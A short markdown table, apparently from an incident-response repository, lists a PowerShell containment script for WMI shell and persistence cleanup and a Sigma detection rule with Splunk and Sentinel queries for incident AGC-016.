| [`Contain-AGC016.ps1`](tools/Contain-AGC016.ps1) | `COMPROMISED-01:C:\SOC-Tools\AGC-016\` & Repo `tools/` | Blue Team lingering WMI shell checker, `root\subscription` persistence sweeper & SHA-256 quarantine utility |
| [`agc016-wmi-process-creation.yml`](detections/agc016-wmi-process-creation.yml) | Repo `detections/` | Portable Sigma detection rule + Splunk SPL & Sentinel KQL queries |
